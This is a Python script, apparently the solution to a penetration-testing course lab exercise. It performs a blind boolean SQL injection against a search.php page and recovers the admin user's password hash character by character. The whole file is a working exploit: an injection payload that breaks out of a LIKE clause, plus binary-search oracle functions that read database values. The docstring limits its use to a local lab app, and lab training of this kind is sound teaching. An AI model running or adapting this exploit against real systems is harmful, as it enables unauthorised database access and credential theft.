#!/usr/bin/env python3
"""PEN-200 Module 07 - blind SQLi exfiltration (Exercise 5 solution).

Recovers a value character-by-character through the BOOLEAN oracle on
search.php, which only ever says "Products found." (true) or "No products
found." (false). We binary-search the ASCII code of each character.

Default target recovers the admin user's MD5 password hash. Everything here
runs ONLY against the local lab app you own. Do not point it elsewhere.

Run from the Kali container (target http://pen200-m07-web/) or from your host
(target http://127.0.0.1:8080/):

    python3 blind_exfil.py                     # uses http://pen200-m07-web/
    python3 blind_exfil.py http://127.0.0.1:8080/
"""
import sys
import urllib.parse
import urllib.request

BASE = sys.argv[1] if len(sys.argv) > 1 else "http://pen200-m07-web/"
TRUE_MARKER = "Products found."

# The scalar subquery whose output we exfiltrate. 0x61646d696e == 'admin'.
SUBQUERY = "(SELECT password_hash FROM users WHERE username=0x61646d696e)"


def oracle(condition: str) -> bool:
    """Return True if the injected boolean condition holds."""
    # Context: WHERE name LIKE '%<q>%'. We close the wildcard+quote, AND our
    # condition, then comment out the trailing '%'.
    payload = f"widget%' AND {condition}-- -"
    url = BASE.rstrip("/") + "/search.php?q=" + urllib.parse.quote(payload)
    with urllib.request.urlopen(url, timeout=10) as r:
        return TRUE_MARKER in r.read().decode(errors="replace")


def char_at(pos: int) -> str:
    """Binary-search the ASCII code of the character at 1-based position pos."""
    lo, hi = 32, 126
    while lo < hi:
        mid = (lo + hi) // 2
        cond = f"ASCII(SUBSTRING({SUBQUERY},{pos},1))>{mid}"
        if oracle(cond):
            lo = mid + 1
        else:
            hi = mid
    return chr(lo)


def length() -> int:
    """Find the length of the target value (grow until '> n' is false)."""
    n = 1
    while oracle(f"LENGTH({SUBQUERY})>={n}"):
        n += 1
    return n - 1


def main() -> None:
    n = length()
    print(f"[*] value length: {n}")
    out = []
    for pos in range(1, n + 1):
        c = char_at(pos)
        out.append(c)
        sys.stdout.write(c)
        sys.stdout.flush()
    print(f"\n[+] recovered: {''.join(out)}")


if __name__ == "__main__":
    main()
